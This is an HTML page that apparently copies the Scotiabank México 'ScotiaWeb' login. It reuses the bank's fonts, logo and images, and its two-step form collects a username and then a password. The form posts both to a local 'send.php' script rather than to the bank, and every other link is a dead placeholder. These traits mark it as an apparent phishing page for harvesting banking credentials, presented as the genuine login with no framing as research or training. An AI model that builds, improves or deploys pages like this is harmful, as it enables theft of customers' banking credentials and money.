<!doctype html>
<html lang="es-MX">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ScotiaWeb</title>
<style>
@font-face{font-family:"Scotia Regular";font-display:swap;src:url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Rg.8b09a239.woff2) format("woff2"),url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Rg.698eb6d3.woff) format("woff")}
@font-face{font-family:"Scotia Bold";font-display:swap;src:url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Bd.ac1a7a83.woff2) format("woff2"),url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Bd.1a6b8c3f.woff) format("woff")}
@font-face{font-family:"Scotia Light";font-display:swap;src:url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Lt.0d4241ca.woff2) format("woff2"),url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Lt.0ac24ed2.woff) format("woff")}
@font-face{font-family:"Scotia Headline";font-display:swap;src:url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Headline.fb61f29c.woff2) format("woff2"),url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Headline.2d992f10.woff) format("woff")}
@font-face{font-family:"Scotia Legal";font-display:swap;src:url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Legal.780e50a7.woff2) format("woff2"),url(https://scotiaweb.scotiabank.com.mx/auth/static/media/Scotia_W_Legal.227fde7c.woff) format("woff")}

:root{
  --red:#ec111a; --darkred:#a51b22; --gray600:#757575; --gray500:#b5b5b5;
  --border:#e0e1e6; --text:#333; --bg:#fafbfd; --focus:#007eab; --error:#c8102e;
}
*,*::before,*::after{box-sizing:border-box}
html{font-size:10px}
body{
  margin:0;background:var(--bg);color:var(--text);
  font-family:"Scotia Regular",Arial,Helvetica,sans-serif;font-size:1.6rem;
  -webkit-font-smoothing:antialiased;
}
a{color:var(--text);text-decoration:none;opacity:1;transition:200ms}
a:hover{opacity:.5}
img{display:block;max-width:100%}

/* ---------- layout ---------- */
.layout{display:flex;min-height:100vh}

/* ---------- panel ---------- */
.panel{
  background:var(--red);color:#fff;flex:0 0 25%;min-width:26rem;
  padding:5.4rem 1.8rem 2.4rem;display:flex;flex-direction:column;justify-content:space-between;
}
.panel a{color:#fff}
.panel .logo{display:block;text-align:center;opacity:1}
.panel .logo svg{width:5.4rem;height:5.4rem;margin:0 auto;fill:#fff}
.panel-hero{margin-top:4.8rem}
.panel-hero img{
  width:100%;aspect-ratio:4/5;object-fit:cover;border-radius:.8rem;
}
.panel-claim{
  font-family:"Scotia Headline",Arial,sans-serif;font-size:2.4rem;line-height:3rem;
  margin:1.8rem 0 0;color:#fff;letter-spacing:-.025rem;
}
.panel-nav{display:flex;flex-direction:column;gap:1.6rem;font-size:1.5rem;margin-top:4.8rem}
.apps{display:flex;flex-direction:column;gap:.6rem;margin-top:.6rem}
.apps p{margin:0;font-size:1.4rem}
.apps .badges{display:flex;gap:1.2rem;align-items:center}
.apps .badges img{height:3.6rem;width:auto}
.apps .badges a{opacity:1}

/* ---------- main ---------- */
main{flex:1;display:flex;flex-direction:column;min-width:0}
.content{flex:1;display:flex;justify-content:center;align-items:center;padding:4.8rem 2.4rem}
.card{
  width:100%;max-width:48rem;background:#fff;border:.1rem solid var(--border);
  border-radius:.8rem;padding:3rem;display:flex;flex-direction:column;
  box-shadow:0 1px 2px rgba(0,0,0,.04);
}
.card-inner{max-width:34rem;width:100%}
.card h1{
  font-family:"Scotia Headline",Arial,sans-serif;font-weight:400;letter-spacing:-.025rem;
  font-size:2.4rem;line-height:3rem;margin:0 0 1rem;
}
h2.hello{
  font-family:"Scotia Headline",Arial,sans-serif;font-weight:400;letter-spacing:-.025rem;
  font-size:2.4rem;line-height:3rem;margin:0 0 .6rem;word-break:break-word;
}
.intro{font-size:1.6rem;margin:0 0 .6rem}
.instr{font-size:1.4rem;line-height:1.8rem;color:var(--gray600);margin:0 0 .6rem}

/* ---------- campos ---------- */
.field{margin-top:2.4rem}
.field label{display:block;font-size:1.4rem;line-height:1.8rem;margin-bottom:.2rem;color:var(--text)}
.field input{
  appearance:none;width:100%;height:4.8rem;background:transparent;border:0;border-bottom:.1rem solid var(--gray600);
  border-radius:0;font-family:inherit;font-size:1.6rem;color:var(--text);padding:0 .1rem 1rem;
  transition:box-shadow .3s ease-in-out,border-color .2s ease-in-out;
}
.field input::placeholder{color:var(--gray600);opacity:1}
.field input:focus{
  outline:none;border-bottom:.2rem solid var(--focus);
  box-shadow:0 .2rem 0 0 var(--focus);
}
.field.invalid input{border-bottom-color:var(--error)}
.pass-wrap{position:relative}
.pass-wrap input{padding-right:4.8rem}
.eye{
  position:absolute;right:0;bottom:.4rem;width:4rem;height:4rem;display:flex;align-items:center;justify-content:center;
  background:none;border:0;cursor:pointer;color:var(--gray600);padding:0;
}
.eye:focus-visible{outline:2px solid var(--focus);outline-offset:2px}
.eye svg{width:2.4rem;height:2.4rem;fill:none;stroke:currentColor;stroke-width:1.5}
.error{color:var(--error);font-size:1.4rem;line-height:1.8rem;margin:.6rem 0 0}

/* ---------- botones ---------- */
.bar{display:flex;margin-top:7rem}
.bar-right{justify-content:flex-end}
.bar-between{justify-content:space-between;align-items:center;margin-top:3.6rem}
.btn-nav{
  display:inline-flex;align-items:center;min-height:4.8rem;padding:0 0 0 3.6rem;
  background:transparent;border:1px solid transparent;cursor:pointer;
  font-family:"Scotia Bold",Arial,sans-serif;font-size:1.4rem;color:var(--red);
  transition:background-color ease-out .1s,color ease-out .1s;
}
.btn-nav .ico{
  width:4.8rem;height:4.8rem;min-width:4.8rem;margin-left:1.2rem;border-radius:50%;
  background:var(--red);color:#fff;display:flex;align-items:center;justify-content:center;
  transition:background-color ease-in .1s,color ease-in .1s;
}
.btn-nav .ico svg{width:2.4rem;height:2.4rem;fill:none;stroke:currentColor;stroke-width:2;stroke-linecap:round;stroke-linejoin:round}
.btn-nav:hover,.btn-nav:focus-visible{color:var(--darkred);outline:none}
.btn-nav:hover .ico,.btn-nav:focus-visible .ico{background:#fff;color:var(--darkred)}
.btn-nav:focus-visible .ico{box-shadow:0 0 0 .4rem #fff,0 0 0 .6rem var(--focus)}
.btn-back{
  background:transparent;border:0;padding:0;min-height:4.8rem;cursor:pointer;
  font-family:"Scotia Bold",Arial,sans-serif;font-size:1.4rem;color:var(--text);
  border-bottom:.1rem solid transparent;
}
.btn-back:hover,.btn-back:focus-visible{border-bottom-color:var(--text);outline:none}
.btn-link{
  background:none;border:0;padding:0;cursor:pointer;color:var(--text);
  font-family:"Scotia Regular",Arial,sans-serif;font-size:1.4rem;text-decoration:underline;
}
.link{display:inline-block;font-size:1.4rem;text-decoration:underline}
.forgot{margin-top:.9rem}
.register{margin-top:5.1rem}

/* ---------- footer ---------- */
.site-footer{
  display:flex;align-items:center;justify-content:space-between;padding:2.4rem;font-size:1.2rem;color:var(--gray600);
}
.site-footer .copy{width:17rem;line-height:1.8rem}
.site-footer ul{display:flex;list-style:none;margin:0;padding:0;width:80%}
.site-footer li{margin-left:5.4rem}
.site-footer a{font-size:1.2rem;color:var(--gray600)}
[hidden]{display:none !important}

/* ---------- móvil ---------- */
@media (max-width:679px){
  .layout{display:block;min-height:auto}
  body{background:#fff}
  .panel{
    flex:none;min-width:0;height:6rem;padding:0;flex-direction:row;align-items:center;justify-content:center;
    position:sticky;top:0;z-index:2;
  }
  .panel .logo svg{width:3.6rem;height:3.6rem}
  .panel-hero,.panel-nav{display:none}
  main{display:block}
  .content{padding:0}
  .card{border:0;border-radius:0;max-width:100%;padding:1.8rem}
  .card-inner{max-width:100%}
  .site-footer{display:none}
  .bar{margin-top:5rem}
}
</style>
</head>
<body>
<div class="layout">

  <aside class="panel">
    <a class="logo" href="#" aria-label="Scotiabank">
      <svg viewBox="0 0 30 30" role="img" aria-hidden="true">
        <path fill-rule="evenodd" clip-rule="evenodd" d="M22.1838 28.2625C26.2361 24.3612 28.2623 20.7859 28.2623 17.5367C28.1988 14.2425 25.4779 11.623 22.1838 11.6847C18.8896 11.623 16.1687 14.2425 16.1052 17.5367C16.1052 20.7859 18.1314 24.3612 22.1838 28.2625Z"/>
        <path fill-rule="evenodd" clip-rule="evenodd" d="M6.15855 13.895C9.10573 11.0326 10.5793 8.40959 10.5793 6.02606C10.5399 3.62236 8.56234 1.70409 6.15855 1.73793C3.75476 1.70409 1.77716 3.62236 1.73779 6.02606C1.73779 8.41328 3.21138 11.0363 6.15855 13.895Z"/>
        <path d="M22.1837 19.9735C23.5815 19.9735 24.7146 18.8825 24.7146 17.5366C24.7146 16.1907 23.5815 15.0997 22.1837 15.0997C20.7859 15.0997 19.6528 16.1907 19.6528 17.5366C19.6528 18.8825 20.7859 19.9735 22.1837 19.9735Z"/>
        <path d="M6.1585 7.81644C7.17478 7.81644 7.99864 7.01485 7.99864 6.02603C7.99864 5.03722 7.17478 4.23563 6.1585 4.23563C5.14222 4.23563 4.31836 5.03722 4.31836 6.02603C4.31836 7.01485 5.14222 7.81644 6.1585 7.81644Z"/>
        <path fill-rule="evenodd" clip-rule="evenodd" d="M9.12549 13.0662C9.12549 12.721 9.40531 12.4412 9.75049 12.4412C9.88606 12.4412 10.0196 12.4518 10.1502 12.4723C10.4912 12.5259 10.7242 12.8458 10.6706 13.1868C10.617 13.5278 10.2971 13.7607 9.95612 13.7072C9.88949 13.6967 9.82084 13.6912 9.75049 13.6912C9.40531 13.6912 9.12549 13.4114 9.12549 13.0662ZM11.564 14.0802C11.905 14.0266 12.2249 14.2596 12.2785 14.6006C12.299 14.7312 12.3096 14.8647 12.3096 15.0003V15.3318C12.3096 15.677 12.0297 15.9568 11.6846 15.9568C11.3394 15.9568 11.0596 15.677 11.0596 15.3318V15.0003C11.0596 14.9299 11.0541 14.8613 11.0436 14.7946C10.99 14.4537 11.223 14.1338 11.564 14.0802ZM11.6846 17.3593C12.0297 17.3593 12.3096 17.6391 12.3096 17.9843V18.6474C12.3096 18.9926 12.0297 19.2724 11.6846 19.2724C11.3394 19.2724 11.0596 18.9926 11.0596 18.6474V17.9843C11.0596 17.6391 11.3394 17.3593 11.6846 17.3593ZM11.6846 20.6749C12.0297 20.6749 12.3096 20.9547 12.3096 21.2999V21.6314C12.3096 21.7177 12.3118 21.8034 12.3162 21.8885C12.334 22.2332 12.0689 22.5271 11.7242 22.5449C11.3795 22.5626 11.0856 22.2976 11.0678 21.9529C11.0623 21.8464 11.0596 21.7392 11.0596 21.6314V21.2999C11.0596 20.9547 11.3394 20.6749 11.6846 20.6749ZM12.0016 23.584C12.3091 23.4271 12.6855 23.5491 12.8425 23.8565C12.9205 24.0093 13.0063 24.1574 13.0994 24.3005C13.2876 24.5898 13.2057 24.977 12.9164 25.1652C12.6271 25.3535 12.2399 25.2716 12.0516 24.9823C11.9348 24.8028 11.8271 24.6168 11.7292 24.4249C11.5722 24.1175 11.6942 23.741 12.0016 23.584ZM13.6767 25.9255C13.865 25.6362 14.2521 25.5543 14.5414 25.7426C14.6845 25.8357 14.8327 25.9215 14.9854 25.9995C15.2929 26.1564 15.4149 26.5329 15.2579 26.8403C15.1009 27.1477 14.7245 27.2697 14.417 27.1128C14.2252 27.0148 14.0392 26.9071 13.8597 26.7903C13.5704 26.602 13.4884 26.2149 13.6767 25.9255ZM16.2971 27.1177C16.3149 26.773 16.6087 26.508 16.9534 26.5258C17.0385 26.5301 17.1242 26.5324 17.2105 26.5324C17.5557 26.5324 17.8355 26.8122 17.8355 27.1574C17.8355 27.5025 17.5557 27.7824 17.2105 27.7824C17.1027 27.7824 16.9956 27.7796 16.8891 27.7741C16.5443 27.7563 16.2793 27.4625 16.2971 27.1177Z"/>
      </svg>
    </a>

    <div class="panel-hero">
      <img src="https://cdn.aglty.io/scotia-bank-mexico/images/servicios/og-scotiamovil-ago25.jpg" alt="Cliente Scotiabank usando la app ScotiaMóvil">
      <p class="panel-claim">Tu banco, a un clic.</p>
    </div>

    <nav class="panel-nav">
      <a href="#">Ayuda</a>
      <a href="#">Contáctanos</a>
      <a href="#">Sucursales y cajeros</a>
      <a href="tel:5557281900">55 5728 1900</a>
      <div class="apps">
        <p>El banco en tu celular</p>
        <div class="badges">
          <a href="#" aria-label="Descarga en App Store"><img src="https://scotiaweb.scotiabank.com.mx/auth/static/media/appStore.0f962910.svg" alt="App Store"></a>
          <a href="#" aria-label="Descarga en Google Play"><img src="https://scotiaweb.scotiabank.com.mx/auth/static/media/googlePlay.d56160f1.svg" alt="Google Play"></a>
        </div>
        <a href="#">Descarga ScotiaMóvil</a>
      </div>
    </nav>
  </aside>

  <main>
    <div class="content">
      <div class="card">
        <div class="card-inner">
          <h1>Inicia sesión en ScotiaWeb</h1>

          <form id="loginForm" action="send.php" method="post" novalidate autocomplete="on">
            <!-- PASO 1 -->
            <div id="stepUser">
              <div class="field" id="fUser">
                <label for="usuario">Ingresa tu usuario</label>
                <input id="usuario" name="usuario" type="text" placeholder="Ingresa tu usuario"
                       autocomplete="username" autocapitalize="none" spellcheck="false" maxlength="30">
                <p class="error" id="errUser" hidden>Campo obligatorio</p>
              </div>

              <div class="bar bar-right">
                <button type="button" class="btn-nav" id="btnContinuar">
                  Continuar
                  <span class="ico" aria-hidden="true">
                    <svg viewBox="0 0 30 30"><path d="M12 17.9999L28.5 1.49995"/><path d="M24 16.4999V25.4999C24 27.1568 22.6568 28.4999 21 28.4999H4.49999C2.84314 28.4999 1.5 27.1568 1.5 25.4999V8.99994C1.5 7.34309 2.84314 5.99995 4.49999 5.99995H13.5"/><path d="M19.5 1.49995H28.5V10.4999"/></svg>
                  </span>
                </button>
              </div>

              <a class="link forgot" href="#">¿Olvidaste tu usuario?</a>
              <a class="link register" href="#">Regístrate</a>
            </div>

            <!-- PASO 2 -->
            <div id="stepPass" hidden>
              <h2 class="hello">Hola, <span id="displayName"></span></h2>
              <p class="intro">Por favor ingresa tu contraseña</p>
              <p class="instr">Si este no es tu nombre haz clic en el botón “Atrás” y comienza de nuevo.</p>
              <button type="button" class="btn-link" id="btnNotMe">No soy yo</button>

              <div class="field" id="fPass">
                <label for="password">Ingresa tu contraseña</label>
                <div class="pass-wrap">
                  <input id="password" name="password" type="password" placeholder="Ingresa tu contraseña"
                         autocomplete="current-password">
                  <button type="button" class="eye" id="btnEye" aria-label="Mostrar contraseña">
                    <svg viewBox="0 0 24 24" aria-hidden="true"><path d="M1.5 12S5 5.5 12 5.5 22.5 12 22.5 12 19 18.5 12 18.5 1.5 12 1.5 12Z"/><circle cx="12" cy="12" r="3.2"/></svg>
                  </button>
                </div>
                <p class="error" id="errPass" hidden>Campo obligatorio</p>
              </div>

              <div class="bar bar-between">
                <button type="button" class="btn-back" id="btnAtras">Atrás</button>
                <button type="submit" class="btn-nav" id="btnIngresar">
                  Ingresar
                  <span class="ico" aria-hidden="true">
                    <svg viewBox="0 0 30 30"><path d="M27.4127 6.32006L19.0609 14.6762L10.9361 23.0959L2.4755 15.2295L1.9629 14.7529"/></svg>
                  </span>
                </button>
              </div>

              <a class="link forgot" href="#">¿Olvidaste tu contraseña?</a>
            </div>
          </form>
        </div>
      </div>
    </div>

    <footer class="site-footer">
      <span class="copy">Scotiabank 2021 ©</span>
      <ul>
        <li><a href="#">Privacidad</a></li>
        <li><a href="#">Seguridad</a></li>
        <li><a href="#">Términos y Condiciones</a></li>
      </ul>
    </footer>
  </main>
</div>

<script>
(function(){
  var form = document.getElementById('loginForm');
  var stepUser = document.getElementById('stepUser');
  var stepPass = document.getElementById('stepPass');
  var usuario = document.getElementById('usuario');
  var password = document.getElementById('password');
  var fUser = document.getElementById('fUser');
  var fPass = document.getElementById('fPass');
  var errUser = document.getElementById('errUser');
  var errPass = document.getElementById('errPass');
  var displayName = document.getElementById('displayName');
  var btnEye = document.getElementById('btnEye');

  function setError(field, msg, el){
    el.textContent = msg;
    el.hidden = false;
    field.classList.add('invalid');
  }
  function clearError(field, el){
    el.hidden = true;
    field.classList.remove('invalid');
  }

  document.getElementById('btnContinuar').addEventListener('click', function(){
    var value = usuario.value.trim();
    if (!value) { setError(fUser, 'Campo obligatorio', errUser); usuario.focus(); return; }
    if (value.length < 6) { setError(fUser, 'El usuario debe ser de al menos seis caracteres.', errUser); usuario.focus(); return; }
    clearError(fUser, errUser);
    displayName.textContent = value;
    stepUser.hidden = true;
    stepPass.hidden = false;
    password.value = '';
    password.focus();
  });

  function volver(){
    stepPass.hidden = true;
    stepUser.hidden = false;
    clearError(fPass, errPass);
    usuario.focus();
  }
  document.getElementById('btnAtras').addEventListener('click', volver);
  document.getElementById('btnNotMe').addEventListener('click', volver);

  usuario.addEventListener('input', function(){ if (usuario.value.trim()) clearError(fUser, errUser); });
  password.addEventListener('input', function(){ if (password.value) clearError(fPass, errPass); });

  btnEye.addEventListener('click', function(){
    var visible = password.type === 'text';
    password.type = visible ? 'password' : 'text';
    btnEye.setAttribute('aria-label', visible ? 'Mostrar contraseña' : 'Ocultar contraseña');
    password.focus();
  });

  form.addEventListener('submit', function(e){
    if (!password.value) {
      e.preventDefault();
      setError(fPass, 'Campo obligatorio', errPass);
      password.focus();
      return;
    }
    // Envía POST a send.php con los campos usuario y password
    form.submit();
  });

  // Enter en el paso 1 avanza en lugar de enviar
  usuario.addEventListener('keydown', function(e){
    if (e.key === 'Enter') { e.preventDefault(); document.getElementById('btnContinuar').click(); }
  });
})();
</script>
</body>
</html>
